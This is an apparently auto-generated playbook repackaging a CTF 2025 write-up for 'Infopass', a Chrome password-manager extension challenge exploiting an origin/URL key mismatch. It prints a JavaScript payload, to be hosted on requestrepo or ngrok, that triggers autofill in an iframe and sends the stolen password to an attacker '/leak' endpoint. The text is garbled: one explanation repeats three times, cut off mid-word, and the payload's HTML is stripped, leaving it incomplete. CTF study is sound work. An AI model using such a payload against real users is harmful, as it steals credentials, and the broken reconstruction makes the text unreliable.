# Infopass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-41D1F2ED003D318C`
> Repository: infobahnctf/CTF-2025
> Original path: web/infopass/README.md
> Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/web/infopass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** CTF 2025
**Difficulty:** 

## Description

There's a logic bug in background.js. The application stores the encrypted password using sender.origin as the key, but the cache uses a key derived from sender.url: At first glance, it seems that sender.origin and url.origin would match, so there shouldn't be a problem. However, this is not always true because manifest.json specifies "match_origin_as_fallback": true. According to the Chrome extension documentationn: "match_origin_as_fallback" - Boolean Optional. Defaults to false. Whether the script should inject in frames that were created by a matching origin, but whose URL or origin may not directly match the pattern. These include frames with different schemes, such as about:, data:, bl

## Concept

There's a logic bug in background.js. The application stores the encrypted password using sender.origin as the key, but the cache uses a key derived from sender.url: At first glance, it seems that sender.origin and url.origin would match, so there shouldn't be a problem. However, this is not always true because manifest.json specifies "match_origin_as_fallback": true. According to the Chrome extension documentationn: "match_origin_as_fallback" - Boolean Optional. Defaults to false. Whether the script should inject in frames that were created by a matching origin, but whose URL or origin may not directly match the pattern. These include frames with different schemes, such as about:, data:, bl

## Objective

Reproduce the documented solution for Infopass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Final payload

## Phases

### exploitation: Solution

There's a logic bug in background.js. The application stores the encrypted password using sender.origin as the key, but the cache uses a key derived from sender.url: At first glance, it seems that sender.origin and url.origin would match, so there shouldn't be a problem. However, this is not always true because manifest.json specifies "match_origin_as_fallback": true. According to the Chrome extension documentationn: "match_origin_as_fallback" - Boolean Optional. Defaults to false. Whether the s

```javascript
const url = new URL(sender.url);
const path = url.origin + url.pathname;

if (cache.has(path)) {
  return cache.get(path);
}
```

### analysis: Final payload

Host the following page using requestrepo or ngrok.

Documented artifact:

  
  
  
  
  Register

  const sleep = (s) => new Promise((r) => setTimeout(r, s));
  (async () => {
    const w = open("about:blank", "lol");
    const form = document.forms[0];
    form.username.value = "" + Math.random();
    form.password.value = "xxx";
    form.submit();

    await sleep(500);

    const iframe = document.querySelector("#iframe");
    iframe.srcdoc = '';

    await sleep(500);
    document.location.assign("/leak?v=" + iframe.contentDocument.querySelector("input[type=password]").value);
  })();

## Source

- Repository: `infobahnctf/CTF-2025`
- Path: `web/infopass/README.md`
- Commit: `4fd49c2a87ef83fbb19d5eb674b149c99a43122d`
- URL: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/web/infopass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
